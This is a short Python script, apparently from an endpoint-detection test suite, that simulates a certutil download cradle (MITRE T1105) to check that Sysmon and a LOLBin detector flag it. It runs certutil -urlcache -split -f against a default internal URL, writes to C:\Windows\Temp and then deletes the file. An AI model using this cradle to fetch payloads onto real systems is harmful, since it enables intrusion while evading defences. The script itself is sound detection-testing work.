"""
T1105 — Certutil Download Cradle Simulation
============================================
Calls certutil.exe with -urlcache -split -f (classic download cradle).
Triggers: Sysmon EID 1 (Process Create) → LolbinDetector
"""
import os
import subprocess
import sys

TARGET_URL = sys.argv[1] if len(sys.argv) > 1 else "http://192.168.100.53:8000/api/clients"
OUTPUT     = r"C:\Windows\Temp\edr_certutil_test.txt"

print(f"[lolbin_certutil] Downloading {TARGET_URL} with certutil...")
r = subprocess.run(
    ["certutil", "-urlcache", "-split", "-f", TARGET_URL, OUTPUT],
    capture_output=True, text=True, timeout=15,
)
print(f"[lolbin_certutil] Exit: {r.returncode}")

# Cleanup
if os.path.exists(OUTPUT):
    os.remove(OUTPUT)
    print("[lolbin_certutil] Temp file removed.")

print("[lolbin_certutil] Done. Sysmon EID 1 should show certutil -urlcache in CommandLine.")
